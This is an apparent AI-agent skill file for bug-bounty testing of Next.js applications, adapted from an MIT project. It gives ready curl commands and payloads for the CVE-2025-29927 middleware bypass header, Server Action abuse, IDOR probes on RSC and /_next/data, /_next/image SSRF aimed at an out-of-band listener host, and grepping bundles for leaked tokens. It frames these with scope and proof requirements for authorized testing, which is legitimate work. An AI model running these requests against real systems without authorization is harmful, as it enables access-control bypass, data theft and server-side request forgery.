---
name: hunt-nextjs
description: 'Hunts Next.js (React) application vulnerabilities — middleware
  authentication/authorization bypass via the x-middleware-subrequest header
  (CVE-2025-29927), Server Actions abuse (unauthenticated/over-permissive POST actions,
  action-id replay), React Server Component (RSC) and /_next/data data leaks and IDOR,
  Incremental Static Regeneration (ISR) cache poisoning, the image-optimizer SSRF in
  /_next/image (url= parameter), and source-map / build-time env exposure
  (NEXT_PUBLIC_*, .env inlined into bundles, /_next/static .js.map). Use when the target
  is a Next.js app (x-powered-by Next.js, /_next/static assets, __NEXT_DATA__, RSC
  flight responses), hunting middleware auth bypass, abusing Server Actions, leaking RSC
  payloads, poisoning ISR, or testing /_next/image SSRF. Activates for /_next/ paths,
  x-middleware-subrequest header tests, Next-Action POST headers, __NEXT_DATA__ parsing,
  and /_next/image?url= probes.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- nextjs
- react
- middleware-bypass
- CVE-2025-29927
- server-actions
- RSC
- ISR-cache-poisoning
- image-optimizer-SSRF
- env-exposure
- bug-bounty
- ATT&CK-T1190
- OWASP-A01
- OWASP-A05
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A01:2021-Broken-Access-Control
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-ssrf
- hunt-auth-bypass
- hunt-idor
- source-leak-hunt
---
# Hunt: Next.js Application Vulnerabilities

## When to Use

Use this skill when the target is a Next.js application — identified by `X-Powered-By: Next.js`,
`/_next/static/*` assets, an inline `__NEXT_DATA__` JSON blob, or React Server Component (RSC)
"flight" responses. The headline bug is **middleware authentication bypass via the
`x-middleware-subrequest` header (CVE-2025-29927)**: a crafted header value makes Next.js skip
middleware entirely, defeating auth/authorization checks implemented there. Beyond it: Server
Actions abuse, RSC/`_next/data` data leaks and IDOR, ISR cache poisoning, the `/_next/image`
optimizer SSRF, and build-time secret exposure.

Value is highest where middleware is the *only* auth gate (App Router apps frequently centralize
authz there), where Server Actions mutate state without their own checks, and where the image
optimizer fetches attacker URLs. Priority targets:

- App Router apps gating `/admin`/`/dashboard` in `middleware.ts` (CVE-2025-29927)
- Server Actions on authenticated pages that don't re-check the session
- `/_next/image` optimizers without a strict `domains`/`remotePatterns` allowlist
- Apps leaking `NEXT_PUBLIC_*` / inlined `.env` values or serving `.js.map`

**Authorization:** only test in-scope Next.js targets under a written engagement. The middleware
bypass reaches protected pages — confirm those routes are in scope and access only test data.
`/_next/image` SSRF makes the server fetch URLs you choose; ISR poisoning changes cached content
served to other users — demonstrate on a low-impact path, confirm out-of-band, and don't poison
production pages real users depend on.

## Prerequisites

- `curl` and Burp (Proxy/Repeater) to craft headers and inspect RSC/flight responses.
- An OOB listener (Collaborator / interactsh) for `/_next/image` SSRF confirmation.
- The Next.js version if discoverable (build manifest, `/_next/static/<buildId>/`); CVE-2025-29927
  affects a broad range fixed in 14.2.25 / 15.2.3 (and backports).
- For source-map work: a `.js.map` reconstructor (see source-leak-hunt).

## The Bypass/Exfil Proof Gate (read first — non-negotiable)

**A tolerated header or a 200 is not a finding. The claim requires an actual auth bypass
(reaching protected content) or real data exfiltration / SSRF callback.**

**NOT confirmation:**
- The app accepted `x-middleware-subrequest` but still returned the login redirect — middleware
  wasn't actually skipped.
- `/_next/image?url=...` returned 200 — the optimizer fetching an *allowed* host is normal; a 200
  is not SSRF.
- An RSC/`__NEXT_DATA__` blob that contains only data the current user may already see.

**IS confirmation:**
- With the bypass header set, a request to a middleware-gated route returns the **protected
  page/content** that the same request without the header is denied.
- An RSC/`_next/data` response leaks **another user's** or server-only data (IDOR/over-fetch).
- `/_next/image?url=` triggers a confirmed **OOB callback** to your listener (SSRF), or reaches
  an internal address.

**Workflow:** pair every bypass/SSRF attempt with a control (same request without the header /
to an allowed host) → confirm the protected content appears or the callback fires → only then
claim. A header the server tolerated but didn't act on is not impact.

## Workflow

### Step 1 — Fingerprint and find the version/build
```bash
curl -sI https://target.com | grep -i 'x-powered-by\|x-nextjs'
curl -s https://target.com | grep -o '/_next/static/[^"/]*/' | head   # buildId
```
Parse `__NEXT_DATA__` for `buildId`, `runtimeConfig`, and page props.

### Step 2 — Middleware auth bypass (CVE-2025-29927)
Middleware runs as an internal subrequest tagged by `x-middleware-subrequest`. Supplying that
header makes Next.js believe middleware already ran and skip it. Target a middleware-gated route
with a control:
```bash
# Control: should redirect to login / 401
curl -s -o /dev/null -w "%{http_code}\n" https://target.com/admin
# Bypass attempt: the value chains the middleware path segments
curl -s -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" \
  https://target.com/admin | head -c 400
# App-Router variants seen in the wild:
#   x-middleware-subrequest: src/middleware
#   x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware
```
Confirmation = the protected page renders with the header but is denied without it.

### Step 3 — Server Actions abuse
App Router Server Actions are POSTs carrying `Next-Action: <action-id>` (and RSC encoding). Hunt
actions that mutate state without re-checking auth, and action-id replay across roles:
```bash
curl -s -X POST https://target.com/dashboard \
  -H 'Next-Action: 7f9c2...<action_id>' \
  -H 'Content-Type: multipart/form-data; boundary=----x' \
  --data-binary $'------x\r\nContent-Disposition: form-data; name="0"\r\n\r\n["arg"]\r\n------x--\r\n'
```
Test the action as a lower-priv user and unauthenticated; a state change that should require a
session/role = broken function-level authorization.

### Step 4 — RSC / _next/data leaks and IDOR
```bash
# Page-data JSON for a route (Pages Router) — often serves props without re-authz
curl -s "https://target.com/_next/data/<buildId>/account.json?id=VICTIM"
# RSC flight fetch (App Router)
curl -s "https://target.com/account?_rsc=1" -H 'RSC: 1' | head -c 600
```
Swap IDs and compare against another user's baseline (see hunt-idor) — RSC over-fetch frequently
serializes server-only fields the UI never shows.

### Step 5 — /_next/image optimizer SSRF
The image optimizer fetches the `url=` parameter. Without a strict allowlist it fetches arbitrary
hosts:
```bash
# Control (allowed host) vs attacker host — confirm OOB
curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/_next/image?url=https%3A%2F%2FYOUR_ID.oast.pro%2Fx&w=64&q=75"
```
A callback to your listener confirms SSRF; try internal addresses and the bypasses in hunt-ssrf.

### Step 6 — ISR cache poisoning
For Incremental Static Regeneration pages, test whether an unkeyed input (header/param reflected
into the cached HTML) lets you poison the shared cache. Demonstrate on a low-traffic path and
confirm a second clean request returns your injected content — don't poison real production pages.

### Step 7 — Source-map & env exposure
```bash
curl -sI "https://target.com/_next/static/chunks/main-<hash>.js.map"   # 200 = source maps live
curl -s  "https://target.com/_next/static/chunks/<hash>.js" | grep -oE 'NEXT_PUBLIC_[A-Z0-9_]+|eyJ[A-Za-z0-9_-]{20,}'
```
`NEXT_PUBLIC_*` is client-exposed by design — a finding only when it carries a secret that
shouldn't be public (validate per source-leak-hunt). `.js.map` exposure hands over original source.

## Payload / Endpoint Reference

```
# Middleware bypass    header x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
                       (App Router: src/middleware[:src/middleware]...)  — CVE-2025-29927
# Server Actions       POST page + Next-Action: <action_id>  → unauth/over-permissive mutation, id replay
# RSC / data leak       /_next/data/<buildId>/<page>.json?id=  ·  ?_rsc=1 / RSC:1 flight fetch  → IDOR/over-fetch
# Image SSRF            /_next/image?url=<attacker|internal>&w=64&q=75  → OOB callback
# ISR poisoning         unkeyed header/param reflected into cached HTML
# Source/env            /_next/static/**/*.js.map  ·  NEXT_PUBLIC_* / inlined .env in bundles
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** Reach a protected route the control request is denied
   (middleware bypass), read another user's/server-only data (RSC/data IDOR), trigger a confirmed
   SSRF callback, or mutate state via an unauthenticated Server Action. Not "a header was accepted."
2. **What does the victim lose?** Access-control integrity (unauth admin access), data
   confidentiality (cross-user/server data), or SSRF-reachable internal exposure. Name it.
3. **Reproducible in 10 minutes from scratch?** The exact request with/without the bypass header,
   the protected content (or callback) it yields, and a re-run — no reliance on a transient build
   or cache state.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Middleware** | Next.js edge function (`middleware.ts`) often holding auth/authz; CVE-2025-29927 lets it be skipped |
| **x-middleware-subrequest** | Internal header marking middleware as already-run; forged, it bypasses middleware |
| **Server Action** | App Router server function invoked via `Next-Action` POST; abusable if it skips authz |
| **RSC / flight** | React Server Component payload; over-fetching serializes server-only fields → leak/IDOR |
| **ISR** | Incremental Static Regeneration; an unkeyed input reflected into the cache → poisoning |
| **/_next/image** | Built-in image optimizer; fetches `url=` server-side → SSRF without a host allowlist |

## Tools & Systems

- **curl / Burp Repeater** — craft the bypass header, Server Action POSTs, and RSC fetches
- **Burp Collaborator / interactsh** — confirm `/_next/image` SSRF callbacks
- **__NEXT_DATA__ / build manifest** — recover `buildId`, routes, and props for data-leak testing
- **source-map reconstructor** — rebuild original source from exposed `.js.map`

## Common Pitfalls

- **Reporting a tolerated header as bypass.** Confirm the *protected content* renders with the
  header and is denied without it (see the Proof Gate).
- **Calling a `/_next/image` 200 SSRF.** Fetching an allowed host is normal — require an OOB
  callback to an attacker/internal address.
- **Treating `NEXT_PUBLIC_*` as a secret.** It's client-exposed by design; only a finding when it
  carries something that shouldn't be public.
- **Poisoning production ISR pages.** Demonstrate on a low-impact path; don't corrupt pages real
  users rely on.
- **Ignoring Server Actions.** They're easy to miss in Burp (opaque `Next-Action` POSTs) but are
  prime broken-authz targets.

## Related Skills & Chains

- **hunt-auth-bypass** — CVE-2025-29927 is a textbook authentication/authorization bypass; this
  skill is the Next.js-specific delivery, hunt-auth-bypass the general discipline.
- **hunt-ssrf** — `/_next/image` is an SSRF source; confirm OOB here, then escalate to cloud
  metadata/internal services with the SSRF skill.
- **hunt-idor** — RSC/`_next/data` over-fetch and id-swap are IDOR at the data-serialization layer.
- **source-leak-hunt** — `.js.map` and inlined-env exposure are source/secret leaks; validate and
  mine them there.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The upstream source was returned only in summarized
form at authoring time; this skill was written from established, accurate Next.js assessment
methodology (middleware bypass CVE-2025-29927, Server Actions abuse, RSC/_next/data leaks, ISR
poisoning, /_next/image SSRF, source-map/env exposure).*
